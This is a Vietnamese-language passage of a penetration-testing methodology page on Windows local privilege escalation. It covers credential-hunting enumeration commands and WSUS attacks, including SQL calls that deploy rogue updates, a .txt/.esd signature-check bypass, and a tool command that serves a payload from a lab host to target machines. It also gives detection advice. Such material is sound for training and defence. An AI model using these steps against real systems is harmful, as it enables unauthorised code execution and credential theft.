# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Nâng quyền đặc quyền cục bộ trên Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Công cụ tốt nhất để tìm các phương thức leo thang đặc quyền cục bộ trên Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Trang này tổng hợp phương pháp luận chung về nâng quyền đặc quyền trên Windows từ một số hướng dẫn nền tảng.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Quy trình liệt kê thực tế cũng dựa trên các buổi hội thảo và danh sách kiểm tra của cộng đồng.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Tài liệu về các cuộc tấn công trong lịch sử có bao gồm bài thuyết trình của DerbyCon về nâng quyền đặc quyền trên Windows.<sup>[[5]](#references)</sup>

Để ôn tập ngắn gọn, hãy dùng [danh sách kiểm tra nâng quyền đặc quyền cục bộ](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Lý thuyết Windows cơ bản

### <span class="translation-source-anchor" id="access-tokens"></span>Mã thông báo truy cập

**Nếu bạn chưa biết mã thông báo truy cập của Windows là gì, hãy đọc trang sau trước khi tiếp tục:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL - DACL/SACL/ACE

**Hãy xem trang sau để biết thêm thông tin về ACL - DACL/SACL/ACE:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Mức độ toàn vẹn

**Nếu bạn chưa biết mức độ toàn vẹn trong Windows là gì, hãy đọc trang sau trước khi tiếp tục:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Các biện pháp kiểm soát bảo mật của Windows

Trong Windows có nhiều yếu tố có thể **ngăn bạn liệt kê hệ thống**, chạy tệp thực thi hoặc thậm chí **phát hiện hoạt động của bạn**. Bạn nên **đọc** **trang** sau và **liệt kê** tất cả các **cơ chế** **phòng vệ** này trước khi bắt đầu quá trình liệt kê để nâng quyền đặc quyền:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Quyền truy cập vật lý cũng có thể biến việc chỉnh sửa NVRAM UEFI khi ngoại tuyến thành chuỗi tấn công DMA trước khi khởi động và vá bộ nhớ Windows `SYSTEM`:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Bảo vệ quản trị viên / nâng quyền im lặng bằng UIAccess

Các tiến trình UIAccess được khởi chạy thông qua `RAiLaunchAdminProcess` có thể bị lợi dụng để đạt mức IL Cao mà không cần lời nhắc khi vượt qua các bước kiểm tra đường dẫn bảo mật của AppInfo. Xem quy trình chuyên biệt vượt qua UIAccess/Bảo vệ quản trị viên tại đây:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Có thể lợi dụng việc truyền bá cấu hình registry hỗ trợ tiếp cận của Secure Desktop để ghi tùy ý vào registry SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Các bản Windows gần đây cũng bổ sung một phương thức nâng quyền cục bộ (LPE) qua **SMB trên cổng tùy ý** , trong đó xác thực NTLM cục bộ có đặc quyền được phản chiếu qua một kết nối TCP SMB được tái sử dụng:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Thông tin hệ thống

Để kiểm kê cục bộ từ một phiên PowerShell hiện có, hãy xem [Liệt kê Windows bằng .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Các ví dụ này bổ sung cho những bước kiểm tra bên dưới mà không khởi chạy các tệp thực thi liệt kê riêng.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Liệt kê thông tin phiên bản

Kiểm tra xem phiên bản Windows có lỗ hổng đã biết nào không (đồng thời kiểm tra các bản vá đã được áp dụng).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Khai thác theo phiên bản

[Trang web](https://msrc.microsoft.com/update-guide/vulnerability) này rất hữu ích để tra cứu thông tin chi tiết về các lỗ hổng bảo mật của Microsoft. Cơ sở dữ liệu này có hơn 4.700 lỗ hổng bảo mật, cho thấy **bề mặt tấn công khổng lồ** mà môi trường Windows tạo ra.

**Trên hệ thống**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas có tích hợp watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — kiểm kê bản dựng hệ điều hành, các bản cập nhật đã cài đặt và những ứng viên tư vấn bảo mật được chọn; hãy xác minh chính xác sản phẩm và các bản cập nhật thay thế trước khi xem kết quả là có thể áp dụng.

Đối với một khai thác cục bộ dành riêng cho phiên bản, hãy kiểm tra cả **kiến trúc của tiến trình đang chạy** lẫn kiến trúc hệ điều hành. Trên Windows 64 bit, tiến trình 32 bit chịu ảnh hưởng của [cơ chế chuyển hướng hệ thống tệp WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` thường trỏ đến thư mục hệ thống 32 bit, trong khi `%windir%\Sysnative` cho phép tiến trình đó truy cập thư mục hệ thống gốc. Bí danh này không khả dụng với tiến trình 64 bit. Ứng viên dựa trên bản dựng hệ điều hành hoặc KB còn thiếu không chứng minh được khả năng khai thác; hãy đối chiếu bản dựng đang chạy, bản cập nhật đã cài đặt hoặc bản thay thế, kiến trúc tiến trình, và các điều kiện tiên quyết của khai thác với [bản tin bảo mật của Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) về vấn đề cụ thể.

Để xem ví dụ về lỗi hỏng bộ nhớ dịch vụ, hãy xem [các độ lệch vòng bộ nhớ dùng chung MIDI do máy khách kiểm soát](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Các độ lệch ngăn xếp đã công bố chỉ áp dụng cho bản dựng được thử nghiệm; đạt được quyền `LOCAL SERVICE` khác với bước [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) tiếp theo để lên quyền `SYSTEM`.<sup>[[44]](#references)</sup>

**Cục bộ với thông tin hệ thống**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Các kho GitHub về khai thác:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Môi trường

Có thông tin xác thực/thông tin Juicy nào được lưu trong các biến môi trường không?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Lịch sử PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Một [hồ sơ PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) có quyền ghi là một manh mối riêng về việc thực thi khi khởi động; hãy kiểm tra xem người dùng có đặc quyền cao hơn có thực sự tải hồ sơ đó hay không trước khi xem đây là một cách leo thang đặc quyền.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Tệp bản ghi phiên PowerShell

Bạn có thể tìm hiểu cách bật tính năng này tại [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` chỉ là ví dụ. [Chính sách ghi bản chép PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) thường lưu tệp trong thư mục Documents của từng người dùng, nhưng thiết lập `OutputDirectory` hoặc lệnh `Start-Transcript -OutputDirectory` có thể chuyển hướng tệp đến thư mục dùng chung hoặc thư mục ẩn. Hãy kiểm tra đường dẫn đầu ra thực tế và ACL của tệp trước khi xem bản ghi: bản ghi có thể chứa tham số lệnh và đầu ra, bao gồm cả thông tin xác thực. Bản ghi phiên có thể đọc được chỉ là manh mối khi nội dung của nó tiết lộ thông tin đăng nhập có đặc quyền cao hơn có thể sử dụng được và danh tính đó có thể đăng nhập trong ngữ cảnh liên quan.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Ghi nhật ký mô-đun PowerShell

Thông tin chi tiết về các lần thực thi pipeline PowerShell được ghi lại, bao gồm các lệnh đã thực thi, lời gọi lệnh và các phần của tập lệnh. Tuy nhiên, có thể không ghi lại đầy đủ thông tin thực thi và kết quả đầu ra.

Để bật tính năng này, hãy làm theo hướng dẫn trong phần "Tệp bản ghi phiên" của tài liệu, chọn **"Ghi nhật ký mô-đun"** thay vì **"Ghi bản chép lời PowerShell"**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Để xem 15 sự kiện gần đây nhất từ nhật ký PowerShell, bạn có thể thực thi:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Ghi nhật ký khối tập lệnh**

Bản ghi đầy đủ về hoạt động và nội dung của quá trình thực thi tập lệnh sẽ được ghi lại, đảm bảo mọi khối mã đều được ghi nhận khi chạy. Quy trình này lưu giữ dấu vết kiểm tra toàn diện cho từng hoạt động, hữu ích cho việc điều tra pháp chứng và phân tích hành vi độc hại. Bằng cách ghi lại mọi hoạt động tại thời điểm thực thi, quy trình này cung cấp thông tin chi tiết về quá trình.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Bạn có thể tìm các sự kiện ghi nhật ký Script Block trong Windows Event Viewer tại đường dẫn: **Nhật ký ứng dụng và dịch vụ > Microsoft > Windows > PowerShell > Hoạt động**.\
Để xem 20 sự kiện gần đây nhất, bạn có thể dùng:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Cài đặt Internet

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Ổ đĩa

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Hướng dẫn trước đó đã tóm tắt rủi ro như sau:

Bạn có thể xâm phạm hệ thống nếu các bản cập nhật không được yêu cầu bằng http**S** mà bằng http.

Điểm cuối WSUS dùng HTTP là manh mối cần xem xét về nguy cơ chặn bắt siêu dữ liệu cập nhật. Việc khai thác còn phụ thuộc vào việc máy khách có sử dụng máy chủ WSUS đó hay không, kẻ tấn công có thể chặn bắt hoặc kiểm soát lưu lượng của máy chủ hay không, cũng như chính sách cài đặt và độ tin cậy cập nhật của máy khách. Chỉ riêng URL không chứng minh được khả năng thực thi mã. [Microsoft khuyến nghị dùng TLS cho siêu dữ liệu WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Trước tiên, hãy kiểm tra xem mạng có sử dụng bản cập nhật WSUS không dùng SSL hay không bằng cách chạy lệnh sau trong cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Hoặc chạy lệnh sau trong PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Nếu nhận được phản hồi như một trong các phản hồi sau:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

Và nếu `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` hoặc `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` bằng `1`.

Phát biểu ban đầu về khả năng áp dụng là:

Khi đó, **có thể khai thác được.** Nếu giá trị trong khóa registry cuối cùng bằng 0 thì mục WSUS sẽ bị bỏ qua.

Khi `UseWUServer` là `1`, Windows Update sử dụng dịch vụ mạng nội bộ đã cấu hình. Điều này xác nhận một điều kiện tiên quyết cho phương thức chặn lưu lượng HTTP, nhưng không chứng minh rằng có thể chặn lưu lượng, khiến hệ thống chấp nhận bản cập nhật độc hại hoặc cài đặt với quyền nâng cao. Khi giá trị này là `0`, chính sách đó không chọn điểm cuối WSUS đã cấu hình này.

Để khai thác các lỗ hổng này, bạn có thể dùng các công cụ như: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- Đây là các tập lệnh khai thác MiTM được vũ khí hóa để chèn bản cập nhật “giả” vào lưu lượng WSUS không dùng SSL.

Đọc nghiên cứu tại đây:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Đọc báo cáo đầy đủ tại đây**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Về cơ bản, đây là lỗ hổng mà lỗi này khai thác:

> Nếu có khả năng sửa đổi proxy của người dùng cục bộ và Windows Update sử dụng proxy được cấu hình trong cài đặt Internet Explorer, thì chúng ta có thể chạy [PyWSUS](https://github.com/GoSecure/pywsus) cục bộ để chặn lưu lượng của chính mình và thực thi mã trên tài sản của mình với quyền người dùng nâng cao.
>
> Hơn nữa, vì dịch vụ WSUS sử dụng cài đặt của người dùng hiện tại nên dịch vụ cũng sẽ dùng kho chứng chỉ của người đó. Nếu tạo chứng chỉ tự ký cho tên máy chủ WSUS và thêm chứng chỉ này vào kho chứng chỉ của người dùng hiện tại, chúng ta sẽ có thể chặn cả lưu lượng WSUS HTTP lẫn HTTPS. WSUS không sử dụng cơ chế tương tự HSTS để triển khai kiểu xác thực “tin cậy khi sử dụng lần đầu” cho chứng chỉ. Nếu người dùng tin cậy chứng chỉ được cung cấp và chứng chỉ có tên máy chủ chính xác, dịch vụ sẽ chấp nhận chứng chỉ đó.

Bạn có thể khai thác lỗ hổng này bằng công cụ [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (khi công cụ này được phát hành).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Lạm dụng bản cập nhật do quản trị viên WSUS kiểm soát

Một phương thức riêng có thể thực hiện khi danh tính hiện tại có quyền **phát hành và phê duyệt** bản cập nhật trên máy chủ WSUS. Kiểm tra tư cách thành viên thực tế của nhóm `WSUS Administrators` trên máy chủ và mọi quyền WSUS được ủy quyền, sau đó xác định nhóm máy tính khách sẽ nhận bản cập nhật đã được phê duyệt. [Microsoft yêu cầu quyền của quản trị viên WSUS để phê duyệt bản cập nhật](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), và [ghi lại mối quan hệ tin cậy khi phát hành](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): máy khách phải tin cậy chứng chỉ ký được dùng cho nội dung phát hành cục bộ. Hãy xác nhận bản cập nhật được đề xuất có chữ ký và được chấp nhận, áp dụng cho mục tiêu và được cài đặt trong ngữ cảnh có đặc quyền cao hơn trước khi coi đây là một phương thức leo thang đặc quyền. Chỉ riêng giá trị HTTP `WUServer` hoặc tên nhóm không đủ để xác lập các điều kiện đó.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Lạm dụng bản cập nhật tùy chỉnh SUSDB: tải trọng không chữ ký thông qua `.txt`/`.esd`

Đây là một lỗi ranh giới tin cậy khác với việc chặn kết nối WSUS qua HTTP: điều kiện tiên quyết là có đủ quyền truy cập vào **các thủ tục được lưu trữ trong cơ sở dữ liệu WSUS (`SUSDB`)** để phát hành và phê duyệt bản cập nhật tùy chỉnh. Một cách thực tế để xâm nhập là chuyển tiếp tài khoản máy tính WSUS thượng nguồn đến một máy chủ MSSQL riêng lưu trữ `SUSDB`; điều kiện tiên quyết chính xác tùy thuộc vào cách triển khai, vì vậy trước tiên hãy liệt kê các quyền `EXECUTE` thay vì mặc định rằng cần có quyền quản trị SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Đối với đường tấn công riêng biệt chuyển tiếp xác thực máy khách WSUS từ HTTP/8530 sang LDAP, SMB hoặc AD CS, xem [Lạm dụng WSUS HTTP để chuyển tiếp NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Xác nhận quyền chuyển tiếp đến cơ sở dữ liệu bên ngoài và quyền thực thi thủ tục

Trong các triển khai WSUS sử dụng SQL Server bên ngoài, trước tiên hãy kiểm tra xem tài khoản máy chủ WSUS có thể xác thực với cơ sở dữ liệu hay không và liệu chuyển tiếp NTLM có đến được trình lắng nghe đó hay không. Vai trò SQL của máy chủ có thể cấp quyền truy cập vào các thủ tục xuất bản bản cập nhật ngay cả khi bị từ chối quyền ghi trực tiếp vào bảng; thao tác `UPDATE` thất bại trên `SUSDB` không chứng minh rằng việc xuất bản bị chặn. Kiểm tra danh tính hiệu lực, tư cách thành viên vai trò và quyền đối với thủ tục trong một phiên SQL được cấp phép trước khi thử tạo bản cập nhật tùy chỉnh.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Định nghĩa thủ tục đang hoạt động và tệp `SoftwareDistributionPackage.xsd` đã cài đặt rất hữu ích khi tái dựng siêu dữ liệu bản cập nhật hợp lệ. Mỗi gói cha và payload con đều cần `UpdateIdentity` (loại phân đoạn `1`), `LocalizedProperties` (`4`) và `ExtendedProperties` (`2`); ghi lại ID bản sửa đổi cục bộ được trả về từ mỗi lần gọi `spImportUpdate` và giữ cho mối quan hệ gói, các giá trị băm, kích thước, URL nội dung và bản sửa đổi nhất quán. Đây là quy trình xuất bản có trạng thái, vì vậy một lần gọi thủ tục được lưu trữ thành công không chứng minh rằng nội dung đã được thực thi ở phía máy khách.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Tạo, nhắm mục tiêu và phê duyệt bản cập nhật

Quy trình bản cập nhật tùy chỉnh sử dụng các thủ tục WSUS hợp lệ như một API xuất bản bị giới hạn. Các chuyển đổi trạng thái quan trọng gồm:<sup>[[38]](#references)</sup>

| Giai đoạn | Các thủ tục được lưu trữ liên quan |
| --- | --- |
| Nhập siêu dữ liệu bản cập nhật | `spImportUpdate` |
| Lưu các phân đoạn XML về điều kiện tiên quyết, thuộc tính bản địa hóa và thuộc tính mở rộng | `spSaveXMLFragment` |
| Liên kết giá trị băm nội dung với URL do kẻ tấn công kiểm soát | `spSetBatchURL` |
| Liệt kê/tạo nhóm máy tính và thêm máy khách vào nhóm | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Phê duyệt cài đặt cho nhóm đó | `spDeployUpdate` với `@actionID = 0` và `@isAssigned = 1` |

Tên tệp, các giá trị băm, kích thước và trình xử lý `CommandLineInstallation` phải nhất quán trong siêu dữ liệu/các phân đoạn đã nhập. Sau khi chỉ định URL nội dung và nhóm đích, bước phê duyệt cuối cùng có dạng như sau; hãy dùng mã định danh bản cập nhật, nhóm và triển khai mới thay vì dùng lại GUID trong ví dụ.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Vượt qua kiểm tra chữ ký dựa trên phần mở rộng

WSUS thường từ chối nội dung thực thi tùy ý chưa được ký. Tuy nhiên, trong `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`, nhánh .NET `VerifyFile` đặt cờ kiểm tra chứng chỉ thành false khi tên tệp được cung cấp kết thúc bằng `.txt` hoặc `.esd`; `CheckCertificateSignature` sau đó bị bỏ qua mà chưa xác minh trước rằng dữ liệu là văn bản hoặc ảnh ESD hợp lệ. Do đó, một tệp PE không bị thay đổi, chẳng hạn có tên `payload.exe.txt`, có thể vượt qua bước xác minh nội dung và sau đó được trình xử lý cài đặt dòng lệnh của bản cập nhật khởi chạy. Đây là lỗi nhầm lẫn chính sách/loại, không phải giả mạo chữ ký.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Tổ chức giai đoạn và tự động hóa tương thích với BITS

Gọi `spDeployUpdate` khiến WSUS tải nội dung đã đăng ký. Máy chủ nguồn phải đáp ứng các yêu cầu HTTP của BITS: chỉ có URL truy cập được là chưa đủ vì quá trình truyền sử dụng luồng `HEAD`/`GET` ban đầu và các yêu cầu theo dải byte. Máy chủ không hỗ trợ Range sẽ tạo ra `EventId=364` trong quá trình đồng bộ WSUS, cho biết BITS yêu cầu tiêu đề giao thức Range.<sup>[[39]](#references)</sup>

PoC nghiên cứu [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) tạo SQL cần thiết cho chuỗi nhập/đoạn/URL/nhóm/triển khai, bao gồm một ứng dụng khách MSSQL đã chỉnh sửa để thực thi SQL đó và cung cấp `BitsWebServer.py` để tổ chức nội dung. Lệnh gọi tối thiểu trong phòng thí nghiệm được ủy quyền là:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Thực thi không cần giám sát và duy trì qua các lần thử lại

Tương tác phía máy khách phụ thuộc vào chính sách. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, tùy chọn `4 - Auto download and schedule install`, khiến bản cập nhật đã được phê duyệt được tải xuống và cài đặt theo lịch đã cấu hình mà không cần người dùng tự chọn. Trong thử nghiệm, một tải trọng có bản cập nhật vẫn ở trạng thái thất bại/chưa hoàn tất được cung cấp lại ngay sau khi tiến trình callback kết thúc, vì vậy hành vi thử lại có thể trở thành cơ chế duy trì thực thi lặp lại; điều này dễ bị phát hiện vì máy khách hiển thị trạng thái cập nhật thất bại.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Các hướng phát hiện và tăng cường bảo mật

Các hướng điều tra hữu ích ở phía máy chủ và máy khách trong chuỗi này gồm:<sup>[[39]](#references)</sup>

- Kiểm tra hoạt động thực thi trong `SUSDB` đối với `spCreateTargetGroup`, `spSetBatchURL` và `spDeployUpdate`; điều tra các nhóm nhắm mục tiêu mới, nguồn nội dung bên ngoài, tải trọng cập nhật `.txt`/`.esd` và các lượt triển khai do những tài khoản không mong đợi thực hiện (đặc biệt là tài khoản không phải máy tính).
- Kiểm tra `C:\Program Files\Update Services\LogFiles` để tìm `ContentSyncAgent`, `FileVerified`, `FileVerficationFailed` (sai chính tả) và `EventId=364`; đối chiếu kết quả xác minh với phần mở rộng và chữ ký nội dung của tải trọng, thay vì tin vào hậu tố.
- Tìm các trường hợp cài đặt Windows Update liên tục thất bại/thử lại, cũng như việc thực thi PE hoặc hoạt động tiến trình con/mạng bất thường từ nội dung mang tên `.txt` hoặc `.esd`.
- Khi được hỗ trợ, hãy yêu cầu Bảo vệ Mở rộng cho Xác thực trên dịch vụ cơ sở dữ liệu, đồng thời giới hạn quyền truy cập mạng cơ sở dữ liệu cho máy chủ WSUS và các hệ thống quản trị được ủy quyền. Giảm thiểu và kiểm tra quyền `EXECUTE` đối với các thủ tục cập nhật tùy chỉnh.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Trình cập nhật tự động của bên thứ ba và IPC của tác tử (leo thang đặc quyền cục bộ)

Nhiều tác tử doanh nghiệp cung cấp một giao diện IPC trên localhost và một kênh cập nhật có đặc quyền. Nếu có thể ép quá trình đăng ký kết nối tới máy chủ của kẻ tấn công và trình cập nhật tin cậy một CA gốc giả mạo hoặc kiểm tra bên ký yếu, người dùng cục bộ có thể gửi một MSI độc hại để dịch vụ SYSTEM cài đặt. Xem kỹ thuật tổng quát hóa (dựa trên chuỗi stAgentSvc của Netskope – CVE-2025-0309) tại đây:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM qua TCP 9401)

Mô tả ban đầu theo phiên bản và ghi chú trinh sát là:

Veeam B&R < `11.0.1.1261` để lộ một dịch vụ localhost trên **TCP/9401** xử lý các thông điệp do kẻ tấn công kiểm soát, cho phép thực thi lệnh tùy ý với quyền **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Trinh sát**: xác nhận cổng đang lắng nghe và phiên bản, chẳng hạn bằng `netstat -ano | findstr 9401` và `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

